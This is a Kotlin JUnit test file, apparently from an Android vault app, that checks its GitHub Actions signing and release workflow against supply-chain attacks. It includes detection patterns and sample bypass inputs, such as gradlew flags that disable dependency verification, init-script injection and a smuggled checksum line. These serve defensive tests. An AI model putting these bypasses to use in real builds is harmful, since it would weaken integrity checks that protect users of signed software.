// SPDX-License-Identifier: GPL-3.0-only
// Copyright (C) 2026 Egt17baa. Additional terms (GNU GPL v3, section 7): see NOTICE.
package app.seguridad.tools

import app.seguridad.vault.EntryType
import app.seguridad.vault.backupCheckAttachments
import app.seguridad.vault.backupCheckEntries
import app.seguridad.vault.backupCheckType
import app.seguridad.vault.backupCheckVersion
import app.seguridad.vault.newMasterProblem
import org.junit.Assert.assertEquals
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import java.io.File
import java.util.concurrent.TimeUnit

/**
 * Audit C-7: what protects the signing key in `.github/workflows/build-apk.yml`, fixed by a test (with C-3 open, the
 * review of a PR is not the only guard). Read as text, as PlatformSourcesTest reads the sources: every action pinned to a
 * commit, no `pull_request_target`, read-only by default and only `publicar` writing, the signing secrets only in
 * trusted runs, and the upload certificate checked against the one of docs/PUBLICAR.md. Each check is a function of the
 * YAML, so [eachCheckFailsOnAnAlteredCopy] shows it red on a copy with its protection taken out.
 */
class WorkflowHardeningTest {
    @get:Rule val tmp = TemporaryFolder()

    private val repo: File = generateSequence(File(".").absoluteFile) { it.parentFile }
        .first { File(it, ".github/workflows/build-apk.yml").isFile }
    private val yaml = File(repo, ".github/workflows/build-apk.yml").readText()
    private val publicar = File(repo, "docs/PUBLICAR.md").readText()

    private val trust = "((startsWith(github.ref, 'refs/tags/v') && github.event_name == 'push') || " +
        "(github.ref == 'refs/heads/main' && github.event_name == 'workflow_dispatch'))"

    /** By hand and off main. */
    private val offMain = "github.event_name == 'workflow_dispatch' && github.ref != 'refs/heads/main'"

    /** The jobs that a run only for row 18 of the field leaves out (R37-3). */
    private val wholeRun = "$offMain && inputs.fila_18 == ''"

    /** The lines that are not comments, with their job (null outside `jobs:`) and without a trailing ` # comment`. */
    private fun lines(y: String): List<Pair<String?, String>> {
        var inJobs = false
        var job: String? = null
        return y.lines().mapNotNull { raw ->
            if (raw.trimStart().startsWith("#") || raw.isBlank()) return@mapNotNull null
            // B-6 of the review of P.5: only the version after an action is cut. «\ # ; exit 0» in a command is no comment for bash.
            val line = raw.replace(Regex("""^(\s*(?:- )?uses: \S+) # v[0-9.]+$"""), "$1")
            if (!line.startsWith(" ")) {
                inJobs = line.trimEnd() == "jobs:"
                job = null
            } else if (inJobs) {
                Regex("""^  ([A-Za-z0-9_-]+):\s*$""").find(line)?.let { job = it.groupValues[1] }
            }
            job to line
        }
    }

    private fun pinning(y: String): List<String> {
        val uses = lines(y).mapNotNull { (_, l) -> Regex("""^\s*(?:-\s+)?uses:\s*(\S+)""").find(l)?.groupValues?.get(1) }
        if (uses.isEmpty()) return listOf("no uses:")
        return uses.filterNot { Regex("""^[A-Za-z0-9_.-]+/[A-Za-z0-9_./-]+@[0-9a-f]{40}$""").matches(it) }
    }

    /** [writer]: the only job that may write; null for a workflow where none may. */
    private fun readOnly(y: String, writer: String? = "publicar"): List<String> {
        val problems = mutableListOf<String>()
        val code = lines(y)
        if (code.any { (_, l) -> "pull_request_target" in l }) problems += "pull_request_target"
        if (code.any { (_, l) -> "write-all" in l }) problems += "write-all"
        val all = y.lines()
        val top = all.indexOf("permissions:")
        if (top < 0) problems += "no top permissions" else {
            val block = all.drop(top + 1).takeWhile { it.startsWith(" ") || it.isBlank() }.filter { it.isNotBlank() && !it.trimStart().startsWith("#") }
            if (block.map { it.trim() } != listOf("contents: read")) problems += "top permissions: $block"
        }
        val writers = code.filter { (_, l) -> Regex(""":\s*["']?write\b""").containsMatchIn(l) }.map { it.first }
        if (writers != listOfNotNull(writer)) problems += "writers: $writers"
        return problems
    }

    /**
     * Task P.5 of 3.0 (RP-22, RA-5): the key exists only in the job firma, which compiles nothing, and these are its lines and
     * no other. What it downloads goes outside the checkout: an artifact with a scripts/publicar/firmar.sh of its own must
     * never replace the one that runs with the key. Nothing is signed before every job that can check something without it.
     * The tag and the commit are looked at in puerta, before the owner is asked to approve (task P.8; I-3 of the review of P.5),
     * and again here: the approval may come days later, with a newer version out (P8-1 of the review of P.8).
     */
    private val firmaJob = """
        |  firma:
        |    if: TRUST
        |    environment: firma
        |    needs: [build, nucleo, misma-so, miri, jvm-check, reproducible, ensayo-firma, ensayo-publicar, puerta]
        |    runs-on: ubuntu-26.04
        |    timeout-minutes: 15
        |    permissions:
        |      actions: read
        |      contents: read
        |    steps:
        |      - uses: CHECKOUT
        |        with:
        |          persist-credentials: false
        |          fetch-depth: 0
        |      - name: Again, now that it was approved
        |        env:
        |          GITHUB_TOKEN: ¤{{ github.token }}
        |        run: exec bash scripts/publicar/puerta.sh
        |JDK
        |BUILD_TOOLS
        |UNSIGNED
        |      - name: Sign
        |        env:
        |          CLAVE_BASE64: ¤{{ secrets.SEGURIDAD_KEYSTORE_BASE64 }}
        |          CLAVE_ALMACEN: ¤{{ secrets.SEGURIDAD_KEYSTORE_PASSWORD }}
        |          CLAVE_ALIAS: ¤{{ secrets.SEGURIDAD_KEY_ALIAS }}
        |          CLAVE_ENTRADA: ¤{{ secrets.SEGURIDAD_KEY_PASSWORD }}
        |        run: bash scripts/publicar/firmar.sh "¤RUNNER_TEMP/sin-firmar/Clavero-sin-firmar.apk" "¤RUNNER_TEMP/Clavero.apk"
        |      - name: Delete the keystore
        |        if: always()
        |        run: rm -rf "¤RUNNER_TEMP"/clavero-firma.*
        |      - uses: UPLOAD
        |        with:
        |          name: Clavero-apk
        |          path: ¤{{ runner.temp }}/Clavero.apk
        |          if-no-files-found: error
        |          retention-days: 35
    """

    /** The one that signs does not approve itself: another job, with no secret, looks at what came out and says its SHA-256. */
    private val comprobarFirmaJob = """
        |  comprobar-firma:
        |    needs: [build, reproducible, firma]
        |    runs-on: ubuntu-26.04
        |    timeout-minutes: 15
        |    permissions:
        |      contents: read
        |    outputs:
        |      sha256: ¤{{ steps.firmado.outputs.sha256 }}
        |    steps:
        |      - uses: CHECKOUT
        |        with:
        |          persist-credentials: false
        |      - name: The source archive is this commit, made again where nothing is compiled
        |        env:
        |          FUENTES: ¤{{ needs.reproducible.outputs.fuentes }}
        |        run: |
        |          version="¤(sed -n 's/^ *versionName = "\(.*\)"¤/\1/p' app/build.gradle.kts)"
        |          bash scripts/publicar/fuentes.sh "¤GITHUB_SHA" "¤version" "¤RUNNER_TEMP/fuentes"
        |          echo "¤FUENTES  ¤RUNNER_TEMP/fuentes/Clavero-¤version-source.tar.gz" | sha256sum --check --strict
        |JDK
        |BUILD_TOOLS
        |UNSIGNED
        |      - uses: DOWNLOAD
        |        with:
        |          name: Clavero-apk
        |          path: ¤{{ runner.temp }}/firmado
        |      - name: The manifest of the signed APK
        |        run: bash scripts/check-manifest.sh --release "¤RUNNER_TEMP/firmado/Clavero.apk"
        |      - name: Only the signature of the upload key was added
        |        id: firmado
        |        run: |
        |          python3 -I scripts/publicar/comprobar-firma.py --sin-firmar "¤RUNNER_TEMP/sin-firmar/Clavero-sin-firmar.apk" \
        |            --firmado "¤RUNNER_TEMP/firmado/Clavero.apk" --huella "¤UPLOAD_CERT_SHA256"
        |          suma="¤(sha256sum < "¤RUNNER_TEMP/firmado/Clavero.apk" | cut -d ' ' -f 1)"
        |          echo "sha256=¤suma" >> "¤GITHUB_OUTPUT"
        |          {
        |            echo "### APK firmado"
        |            echo
        |            echo "Huella SHA-256 del certificado, la de la clave de subida: \`¤UPLOAD_CERT_SHA256\`"
        |            echo
        |            echo "SHA-256 de \`Clavero.apk\`: \`¤suma\`"
        |          } >> "¤GITHUB_STEP_SUMMARY"
    """

    /** The rehearsal of the signing, with a throwaway key: before asking for the approval, and never near the environment. */
    private val ensayoFirmaJob = """
        |  ensayo-firma:
        |    if: startsWith(github.ref, 'refs/tags/v') || github.event_name == 'workflow_dispatch'
        |    needs: [build]
        |    runs-on: ubuntu-26.04
        |    timeout-minutes: 20
        |    permissions:
        |      contents: read
        |    steps:
        |      - uses: CHECKOUT
        |        with:
        |          persist-credentials: false
        |JDK
        |BUILD_TOOLS
        |UNSIGNED
        |      - name: Rehearse the signing with a throwaway key
        |        run: bash scripts/publicar/ensayo-firma.sh "¤RUNNER_TEMP/sin-firmar/Clavero-sin-firmar.apk"
    """

    /**
     * Task P.6 (O-7, RP-25): the archive that is published as the source code gives the APK that is signed, byte for byte. In
     * another path and with empty caches, and with its own control inside each script. If it does not, the APK it gave stays.
     */
    private val reproducibleJob = """
        |  reproducible:
        |    if: startsWith(github.ref, 'refs/tags/v') || github.event_name == 'workflow_dispatch'
        |    needs: [build]
        |    runs-on: ubuntu-26.04
        |    timeout-minutes: 60
        |    permissions:
        |      contents: read
        |    outputs:
        |      fuentes: ¤{{ steps.fuentes.outputs.sha256 }}
        |    steps:
        |      - uses: CHECKOUT
        |        with:
        |          persist-credentials: false
        |      - name: Check the Gradle wrapper (see the build job)
        |        run: echo "621008afc4f5d59357fcf06ffa644dd5aade5e091bdc363742710445f73cdaf8  gradle/wrapper/gradle-wrapper.jar" | sha256sum --check --strict
        |JDK
        |      - name: The exact JDK
        |        run: |
        |          java -version
        |          java -version 2>> "¤GITHUB_STEP_SUMMARY"
        |      - name: Install the Rust core's toolchain and cargo-ndk
        |        run: |
        |          (cd nucleo && rustup toolchain install)
        |          cargo install cargo-ndk --version 4.1.2 --locked
        |      - name: Install the Android SDK and NDK, each with its SHA-256
        |        run: |
        |          sdk="¤RUNNER_TEMP/android-sdk"
        |          bash scripts/android-sdk.sh "¤sdk"
        |          {
        |            echo "ANDROID_HOME=¤sdk"
        |            echo "ANDROID_SDK_ROOT=¤sdk"
        |            echo "ANDROID_NDK_HOME=¤sdk/ndk/30.0.16248370"
        |          } >> "¤GITHUB_ENV"
        |      - name: The control of the source archive
        |        run: bash scripts/publicar/fuentes.sh --control "¤GITHUB_SHA"
        |      - name: The source archive of this commit
        |        id: fuentes
        |        run: |
        |          version="¤(sed -n 's/^ *versionName = "\(.*\)"¤/\1/p' app/build.gradle.kts)"
        |          bash scripts/publicar/fuentes.sh "¤GITHUB_SHA" "¤version" "¤RUNNER_TEMP/fuentes"
        |          echo "sha256=¤(cut -d ' ' -f 1 "¤RUNNER_TEMP/fuentes/Clavero-¤version-source.tar.gz.sha256")" >> "¤GITHUB_OUTPUT"
        |UNSIGNED
        |      - name: The same APK from the source archive, in another path
        |        run: bash scripts/publicar/reproducir.sh "¤RUNNER_TEMP"/fuentes/Clavero-*-source.tar.gz "¤RUNNER_TEMP/sin-firmar/Clavero-sin-firmar.apk" "¤RUNNER_TEMP/otra-carpeta-para-compilar"
        |      - uses: UPLOAD
        |        with:
        |          name: Clavero-fuentes
        |          path: ¤{{ runner.temp }}/fuentes
        |          if-no-files-found: error
        |      - uses: UPLOAD
        |        if: failure()
        |        with:
        |          name: Clavero-recompilado
        |          path: ¤{{ runner.temp }}/otra-carpeta-para-compilar/Clavero-recompilado.apk
        |          if-no-files-found: ignore
    """

    /**
     * Task P.8 (I-3 of the review of P.5): what can be refused is refused here, before the owner is asked to approve. In every
     * trusted run, also by hand from main: if it were skipped, firma would be too.
     */
    private val puertaJob = """
        |  puerta:
        |    if: TRUST
        |    runs-on: ubuntu-26.04
        |    timeout-minutes: 10
        |    permissions:
        |      actions: read
        |      contents: read
        |    steps:
        |      - uses: CHECKOUT
        |        with:
        |          persist-credentials: false
        |          fetch-depth: 0
        |      - name: The commit is on main and, on a tag, the version can be published
        |        env:
        |          GITHUB_TOKEN: ¤{{ github.token }}
        |        run: exec bash scripts/publicar/puerta.sh --resumen
    """

    /** Always: a change that breaks publicar.py is seen in its own PR, not on the day of the tag. */
    private val ensayoPublicarJob = """
        |  ensayo-publicar:
        |    needs: [build]
        |    runs-on: ubuntu-26.04
        |    timeout-minutes: 15
        |    permissions:
        |      contents: read
        |    steps:
        |      - uses: CHECKOUT
        |        with:
        |          persist-credentials: false
        |JDK
        |      - name: Rehearse the publishing against a local server
        |        run: python3 -I scripts/publicar/ensayo-publicar.py
        |BUILD_TOOLS
        |UNSIGNED
        |      - name: The source archive of this commit
        |        run: |
        |          version="¤(sed -n 's/^ *versionName = "\(.*\)"¤/\1/p' app/build.gradle.kts)"
        |          bash scripts/publicar/fuentes.sh "¤GITHUB_SHA" "¤version" "¤RUNNER_TEMP/fuentes"
        |      - name: The whole chain, with the real files and a throwaway key
        |        run: python3 -I scripts/publicar/ensayo-publicar.py --sin-firmar "¤RUNNER_TEMP/sin-firmar/Clavero-sin-firmar.apk" --fuentes "¤RUNNER_TEMP"/fuentes/Clavero-*-source.tar.gz
    """

    /**
     * Task P.8 (AD-13; B-3 of the review of P.5): the only job that writes, only on a pushed tag, and only what other jobs
     * checked: the signed APK with the sum comprobar-firma gave (the one of build is that of the unsigned APK) and the source
     * archive with the one of reproducible. The licence and the notices come out of that archive (P6-4 of the review of P.6).
     */
    private val publicarJob = """
        |  publicar:
        |    if: github.event_name == 'push' && startsWith(github.ref, 'refs/tags/v')
        |    environment: publicacion
        |    needs: [build, reproducible, puerta, firma, comprobar-firma]
        |    runs-on: ubuntu-26.04
        |    timeout-minutes: 30
        |    concurrency:
        |      group: publicar
        |      cancel-in-progress: false
        |    permissions:
        |      actions: read
        |      contents: write
        |    steps:
        |      - uses: CHECKOUT
        |        with:
        |          persist-credentials: false
        |          fetch-depth: 0
        |      - name: Again, now that it was approved
        |        env:
        |          GITHUB_TOKEN: ¤{{ github.token }}
        |        run: exec bash scripts/publicar/puerta.sh
        |      - uses: DOWNLOAD
        |        with:
        |          name: Clavero-apk
        |          path: ¤{{ runner.temp }}/firmado
        |      - uses: DOWNLOAD
        |        with:
        |          name: Clavero-fuentes
        |          path: ¤{{ runner.temp }}/fuentes
        |      - name: The six files, and what is published is what was checked
        |        env:
        |          FIRMADO: ¤{{ needs.comprobar-firma.outputs.sha256 }}
        |          FUENTES: ¤{{ needs.reproducible.outputs.fuentes }}
        |        run: |
        |          [[ "¤FIRMADO" =~ ^[0-9a-f]{64}¤ ]] || { echo "::error::comprobar-firma no ha dado una suma SHA-256."; exit 1; }
        |          [[ "¤FUENTES" =~ ^[0-9a-f]{64}¤ ]] || { echo "::error::reproducible no ha dado una suma SHA-256."; exit 1; }
        |          apk="Clavero-¤GITHUB_REF_NAME.apk"
        |          fuentes="Clavero-¤{GITHUB_REF_NAME#v}-source.tar.gz"
        |          mkdir "¤RUNNER_TEMP/publicar"
        |          cp "¤RUNNER_TEMP/firmado/Clavero.apk" "¤RUNNER_TEMP/publicar/¤apk"
        |          cp "¤RUNNER_TEMP/fuentes/¤fuentes" "¤RUNNER_TEMP/publicar/¤fuentes"
        |          cd "¤RUNNER_TEMP/publicar"
        |          echo "¤FIRMADO  ¤apk" > "¤apk.sha256"
        |          echo "¤FUENTES  ¤fuentes" > "¤fuentes.sha256"
        |          sha256sum --check --strict "¤apk.sha256" "¤fuentes.sha256"
        |          tar -xzOf "¤fuentes" "¤{fuentes%-source.tar.gz}/LICENSE" > LICENSE.txt
        |          tar -xzOf "¤fuentes" "¤{fuentes%-source.tar.gz}/NOTICE" > NOTICE.txt
        |      - name: Publish, whole or not at all
        |        env:
        |          GITHUB_TOKEN: ¤{{ github.token }}
        |        run: |
        |          exec python3 -I scripts/publicar/publicar.py --api "¤GITHUB_API_URL" --repo "¤GITHUB_REPOSITORY" --etiqueta "¤GITHUB_REF_NAME" --commit "¤GITHUB_SHA" \
        |            --notas "docs/versiones/¤GITHUB_REF_NAME.md" --bloque scripts/publicar/bloque-notas.md --archivos "¤RUNNER_TEMP/publicar"
    """

    /** Task P.8: what anyone downloads, checked without a token that writes. It cannot undo anything: it warns. */
    private val comprobarPublicadaJob = """
        |  comprobar-publicada:
        |    if: ¤{{ !cancelled() && needs.comprobar-firma.result == 'success' && needs.publicar.result != 'skipped' }}
        |    needs: [build, reproducible, comprobar-firma, publicar]
        |    runs-on: ubuntu-26.04
        |    timeout-minutes: 20
        |    permissions:
        |      contents: read
        |      attestations: read
        |    steps:
        |      - uses: CHECKOUT
        |        with:
        |          persist-credentials: false
        |JDK
        |BUILD_TOOLS
        |UNSIGNED
        |      - name: What anyone downloads is what was checked
        |        env:
        |          FIRMADO: ¤{{ needs.comprobar-firma.outputs.sha256 }}
        |          FUENTES: ¤{{ needs.reproducible.outputs.fuentes }}
        |          GH_TOKEN: ¤{{ github.token }}
        |        run: bash scripts/publicar/comprobar-publicada.sh "¤RUNNER_TEMP/sin-firmar/Clavero-sin-firmar.apk" "¤UPLOAD_CERT_SHA256" "¤RUNNER_TEMP/publicada"
    """

    private val signingJobs: Map<String, List<String>> = mapOf(
        "firma" to firmaJob, "comprobar-firma" to comprobarFirmaJob, "ensayo-firma" to ensayoFirmaJob, "reproducible" to reproducibleJob,
        "puerta" to puertaJob, "ensayo-publicar" to ensayoPublicarJob, "publicar" to publicarJob, "comprobar-publicada" to comprobarPublicadaJob,
    ).mapValues { (_, job) ->
        job.replace(
            "|JDK\n",
            "|      - name: Install the JDK, with its SHA-256\n              |        run: bash scripts/jdk.sh \"¤RUNNER_TEMP/jdk\"\n",
        ).replace(
            "BUILD_TOOLS",
            """      - name: Install the build-tools, with their SHA-256
              |        run: |
              |          bash scripts/android-sdk.sh "¤RUNNER_TEMP/android-sdk" --solo build-tools
              |          echo "ANDROID_HOME=¤RUNNER_TEMP/android-sdk" >> "¤GITHUB_ENV"""",
        ).replace(
            "UNSIGNED",
            """      - uses: DOWNLOAD
              |        with:
              |          name: Clavero-sin-firmar
              |          path: ¤{{ runner.temp }}/sin-firmar
              |      - name: The unsigned APK is the one build checked
              |        env:
              |          SUMA: ¤{{ needs.build.outputs.sha256 }}
              |        run: |
              |          [[ "¤SUMA" =~ ^[0-9a-f]{64}¤ ]] || { echo "::error::build no ha dado una suma SHA-256."; exit 1; }
              |          echo "¤SUMA  ¤RUNNER_TEMP/sin-firmar/Clavero-sin-firmar.apk" | sha256sum --check --strict""",
        ).trimMargin()
            .replace("TRUST", trust.removeSurrounding("(", ")"))
            .replace("CHECKOUT", "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1")
            .replace("DOWNLOAD", "actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093")
            .replace("UPLOAD\n", "actions/upload-artifact@ea165f8d65b6e75b540449e92b4886f43607fa02\n")
            .replace('¤', '$').lines().filter { it.isNotBlank() }
    }

    private fun signingJobProblems(y: String): List<String> = signingJobs.flatMap { (job, expected) ->
        val found = lines(y).filter { it.first == job }.map { it.second.trimEnd() }
        (found - expected.toSet()).map { "$job has «${it.trim()}»" } + (expected - found.toSet()).map { "$job lacks «${it.trim()}»" } +
            if (found == expected) emptyList() else listOf("$job is not its lines, in their order")
    }

    /** The secrets, only in firma; and what publishes, only after the check of the signed APK. The problems, or none. */
    private fun secrets(y: String): List<String> {
        val problems = (signingJobProblems(y) + outside(y) + disguises(y)).toMutableList()
        val code = lines(y).map { it.first to it.second.trimEnd() }
        val environments = code.filter { (_, l) -> Regex("""^\s*(- )?["']?environment["']?\s*:""").containsMatchIn(l) }
        if (environments != listOf("firma" to "    environment: firma", "publicar" to "    environment: publicacion")) problems += "environments: $environments"
        val miri = "- name: Miri (the allocator, the secrets, the primitives with unsafe or passwords and the wiping)"
        for ((job, l) in code) {
            if (job != "firma" && (Regex("""\bsecrets\b""", RegexOption.IGNORE_CASE).containsMatchIn(l) && !(job == "miri" && l.trim() == miri) || l.contains("SEGURIDAD_", ignoreCase = true))) problems += "$job: ${l.trim()}"
        }
        // DP-7: no job of Google Play, that is, no second door to the key.
        if (code.any { (_, l) -> "bundleRelease" in l || ".aab" in l || "play-" in l }) problems += "a job of Google Play"
        // build runs always, so the signing never waits for a job that was skipped, and what it gives is the sum of its APK.
        val build = code.filter { it.first == "build" }.map { it.second }.takeWhile { it != "    steps:" }
        if (build != listOf("  build:", "    runs-on: ubuntu-26.04", "    timeout-minutes: 45", "    outputs:", "      sha256: \${{ steps.sin-firmar.outputs.sha256 }}", "      text: \${{ steps.text.outputs.text }}")) problems += "build: $build"
        // Task P.8: the token of the run is given by name only to the steps that need it, and only one of them can write.
        val tokens = code.filter { (_, l) -> Regex("""github\s*(\.\s*token|\[)|toJSON\(\s*github\s*\)""", RegexOption.IGNORE_CASE).containsMatchIn(l) }.map { it.first }
        if (tokens != listOf("puerta", "firma", "publicar", "publicar", "comprobar-publicada")) problems += "github.token: $tokens"
        if (code.any { it.first == "release-apk" }) problems += "release-apk"
        problems += publishers(y, scripts)
        return problems + checkouts(y)
    }

    private val scripts = File(repo, "scripts").walkTopDown().filter { it.isFile }.associate { it.relativeTo(repo).path to it.readText() }

    /** Task P.8 (AD-13): only publicar.py makes, changes or publishes a release. Its rehearsal and its stand-in never leave the machine. */
    private fun publishers(y: String, scripts: Map<String, String>): List<String> {
        val alone = setOf("scripts/publicar/publicar.py", "scripts/publicar/ensayo-publicar.py", "scripts/publicar/github_de_mentira.py")
        val writes = Regex("""softprops|gh-release|\bgh\s+release\s+(?!verify\b|verify-asset\b)|\bgh\s+api\b|\bdraft\b|uploads\.github\.com|/releases/?["'\s]|make_latest""", RegexOption.IGNORE_CASE)
        fun found(name: String, code: List<String>) = code.filter { !it.trimStart().startsWith("#") && writes.containsMatchIn(it) }.map { "$name: ${it.trim()}" }
        return lines(y).filter { writes.containsMatchIn(it.second) }.map { "${it.first}: ${it.second.trim()}" } +
            (scripts - alone).flatMap { (name, text) -> found(name, text.lines()) }
    }

    /**
     * M-2 of the review of P.5: what is outside `jobs:` reaches every job, firma too (a BASH_ENV there runs in the step with the
     * key), so it is these lines and no other. An input is only a value until something reads it: [inputOfRow18] says who does.
     */
    private val outsideTheJobs = """
        |name: Build APK
        |on:
        |  push:
        |    branches: [main, "claude/**"]
        |    tags: ["v*"]
        |  pull_request:
        |  workflow_dispatch:
        |    inputs:
        |      fila_18:
        |        description: "Solo fuera de main: veces (1 a 300) que se repite la fila 18 del campo de prueba, en lugar de los demás emuladores"
        |        type: string
        |        required: false
        |        default: ""
        |      copias_2x:
        |        description: "Solo fuera de main: hace además una copia real con cada APK publicado de la 2.x (tarea 3.6)"
        |        type: boolean
        |        required: false
        |        default: false
        |permissions:
        |  contents: read
        |env:
        |  UPLOAD_CERT_SHA256: 45621DA96189D23D3E6B25D16A24854F562EC99BD1A001255F21187CD77989D8
        |jobs:
    """.trimMargin().lines().filter { it.isNotBlank() }

    private fun outside(y: String): List<String> {
        val found = lines(y).filter { it.first == null }.map { it.second.trimEnd() }
        return if (found == outsideTheJobs) emptyList() else listOf("outside the jobs: ${found - outsideTheJobs.toSet()} / ${outsideTheJobs - found.toSet()}")
    }

    /** M-1 and B-6: what makes a line be another thing than what is read here. GitHub does not look at the case of its names. */
    private fun disguises(y: String): List<String> {
        val all = y.lines()
        // RP5-2 of the repaso of P.5: YAML joins the two parts of a text cut with \ at the end of a line.
        val cut = all.filter { Regex("""\{\{(?!.*\}\})|[${'$'}{]\\$""").containsMatchIn(it) }.map { "an expression cut in two lines: ${it.trim()}" }
        return cut + all.filter { Regex("""\\[uUx][0-9A-Fa-f]""").containsMatchIn(it) }.map { "escaped: ${it.trim()}" } +
            all.zipWithNext().filter { (a, b) -> a.endsWith("\\") && b.trimStart().startsWith("#") }.map { (_, b) -> "a comment inside a command: ${b.trim()}" }
    }

    private fun checkouts(y: String): List<String> {
        val problems = mutableListOf<String>()
        val all = y.lines()
        all.withIndex().filter { (_, l) -> Regex("""uses:\s*actions/checkout@""").containsMatchIn(l) && !l.trimStart().startsWith("#") }.forEach { (i, l) ->
            if (all.drop(i + 1).take(3).none { it.trim() == "persist-credentials: false" }) problems += "checkout without persist-credentials: false (${i + 1}: ${l.trim()})"
        }
        return problems
    }

    private fun certificate(y: String, publicar: String): List<String> {
        val problems = mutableListOf<String>()
        val published = Regex("""certificate SHA-256 digest: ([0-9a-f]{64})""").find(publicar)?.groupValues?.get(1)
        val pinned = Regex("""^\s*UPLOAD_CERT_SHA256:\s*([0-9A-Fa-f]{64})\s*$""", RegexOption.MULTILINE).find(y)?.groupValues?.get(1)
        if (published == null || pinned == null || !published.equals(pinned, ignoreCase = true)) problems += "UPLOAD_CERT_SHA256 $pinned, PUBLICAR $published"
        // Task P.5: comprobar-firma compares it (its lines are fixed, above), and nothing sets it again.
        if (OLD_UPLOAD_CERT.equals(pinned, ignoreCase = true)) problems += "UPLOAD_CERT_SHA256 is the old key"
        val uses = lines(y).filter { (_, l) -> "UPLOAD_CERT_SHA256" in l && "echo " !in l }.map { it.first }
        if (uses != listOf(null, "comprobar-firma", "comprobar-publicada")) problems += "UPLOAD_CERT_SHA256 in $uses"
        return problems
    }

    /** I-1 of the review of P.5: with a sum of several lines, `sha256sum --check` could look at another file. Runs the step of each job. */
    @Test fun theSumOfTheUnsignedApkIsOneSum() {
        val apk = File(tmp.root, "sin-firmar/Clavero-sin-firmar.apk").apply { parentFile!!.mkdirs(); writeText("apk") }
        fun sum(b: ByteArray) = java.security.MessageDigest.getInstance("SHA-256").digest(b).joinToString("") { "%02x".format(it) }
        for (job in listOf("reproducible", "ensayo-firma", "firma", "comprobar-firma", "comprobar-publicada")) {
            val body = step(yaml, job, "The unsigned APK is the one build checked")!!.dropWhile { "run:" !in it }
            val script = if (body[0].trim() == "run: |") body.drop(1).joinToString("\n") else body[0].substringAfter("run: ")
            fun run(sum: String): Int = ProcessBuilder("bash", "-e", "-c", script).redirectErrorStream(true).redirectOutput(File(tmp.root, "log"))
                .apply { environment() += mapOf("SUMA" to sum, "RUNNER_TEMP" to tmp.root.path) }.start().waitFor()
            assertEquals(job, 0, run(sum(apk.readBytes())))
            for (bad in listOf("", sum(byteArrayOf(1)), "${sum(byteArrayOf())}  /dev/null\n#", "${sum(apk.readBytes())}\n")) assertTrue("$job: $bad", run(bad) != 0)
        }
    }

    /**
     * B-5 of the review of P.5: nothing turns off the checksums of Gradle: neither an option of gradlew, nor a property, nor the
     * API of the build files. Only regenerar-metadatos.sh writes them again.
     */
    private fun checksumsOff(name: String, text: String): List<String> {
        val code = text.replace(Regex("""\\\n\s*"""), " ").lines().filter { l -> listOf("#", "//").none { l.trimStart().startsWith(it) } }
        // RP5-5 of the repaso of P.5: without the quotes, which the shell takes off too; and an init script can do all of this from outside.
        return code.map { it.replace(Regex("[\"']"), "") }.filter { l ->
            Regex("""--dependency-verif|dependency\.verification\b|disableDependencyVerification""").containsMatchIn(l) && "schema.gradle.org" !in l ||
                Regex("""\bgradlew?\b.*\s(-F|-I|--init-script)""").containsMatchIn(l) ||
                name != "scripts/regenerar-metadatos.sh" && Regex("""--write-verif|\bgradlew?\b.*\s-M""").containsMatchIn(l)
        }.map { "$name: ${it.trim()}" }
    }

    @Test fun nothingTurnsOffTheChecksumsOfGradle() {
        val files = listOf(".github", "scripts", "gradle", "app", "jvm-check").flatMap { d ->
            File(repo, d).walkTopDown().onEnter { it.name !in listOf("build", "src", ".gradle") }.filter { it.isFile && it.extension in listOf("yml", "yaml", "sh", "py", "kts", "gradle", "properties") }.toList()
        } + repo.listFiles { f -> f.isFile && f.extension in listOf("kts", "gradle", "properties", "sh", "bat") || f.name == "gradlew" }!!
        val names = files.map { it.relativeTo(repo).path }
        for (f in listOf("gradle.properties", "jvm-check/gradle.properties", "settings.gradle.kts", ".github/workflows/build-apk.yml", "scripts/gradle-complementos.sh", "gradlew", "gradlew.bat")) assertTrue(f, f in names)
        assertEquals(emptyList<String>(), files.flatMap { checksumsOff(it.relativeTo(repo).path, it.readText()) })
        for (bad in listOf(
            "run: ./gradlew :app:cargoAndroid --no-daemon -F lenient", "./gradlew -Foff help", "./gradlew help \\\n  --dependency-verification off", "org.gradle.dependency.verification=off",
            "GRADLE_OPTS=-Dorg.gradle.dependency.verification=lenient", "resolutionStrategy.disableDependencyVerification()", "./gradlew -M sha256 help", "./gradlew --write-verification-metadata sha256 help",
            "./gradlew help \"-F\" lenient", "./gradlew help '-F' off", "./gradlew -I x.gradle help", "./gradlew --init-script x.gradle help",
            "DEFAULT_JVM_OPTS='\"-Xmx64m\" \"-Dorg.gradle.dependency.verification=off\"'", "./gradlew help --dependency-\"verification\" off",
        )) assertTrue(bad, checksumsOff("x", bad).isNotEmpty())
        assertEquals(emptyList<String>(), checksumsOff("x", "awk -F '\\t' x\ngrep -F y"))
    }

    /** The lines of one step of [job] (from its `- name:` to the next step at the same indent), or null. */
    private fun step(y: String, job: String, name: String): List<String>? {
        val code = lines(y).filter { it.first == job }.map { it.second }
        val start = code.indexOfFirst { it.trim() == "- name: $name" }
        if (start < 0) return null
        val indent = code[start].length - code[start].trimStart().length
        val end = (start + 1 until code.size).firstOrNull { i ->
            val l = code[i]
            l.length - l.trimStart().length <= indent && l.trimStart().startsWith("- ")
        } ?: code.size
        return code.subList(start, end)
    }

    private fun stepIndex(y: String, job: String, name: String): Int =
        lines(y).filter { it.first == job }.indexOfFirst { it.second.trim() == "- name: $name" }

    /**
     * Task P.5 of 3.0 took the jobs of Google Play out (DP-7); check-manifest.sh still reads an AAB, in case they are ever made
     * again. That a v* tag is looked at before anything is signed (2.1.2, R-30) is in the lines of puerta and firma, and in PuertaTest.
     */
    private fun readsAnAab(script: String): List<String> {
        val problems = mutableListOf<String>()
        if ("base/manifest/AndroidManifest.xml" !in script || "base/resources.pb" !in script) problems += "check-manifest.sh does not read an AAB"
        return problems
    }

    /** I-1, m-1 and m-2: what scripts/check-tag-order.sh must do (its behaviour is tried on a scratch repo, task 12). */
    private fun tagScript(script: String): List<String> {
        val problems = mutableListOf<String>()
        val code = script.lines().filterNot { it.trimStart().startsWith("#") }.joinToString("\n")
        // Round 2 (m-A): no leading zeros, so v2.01.1 is never signed and never counts as an earlier version.
        val number = "(0|[1-9][0-9]*)"
        val strict = "'^v$number\\.$number\\.$number\$'"
        for (needed in listOf(
            "re=$strict",
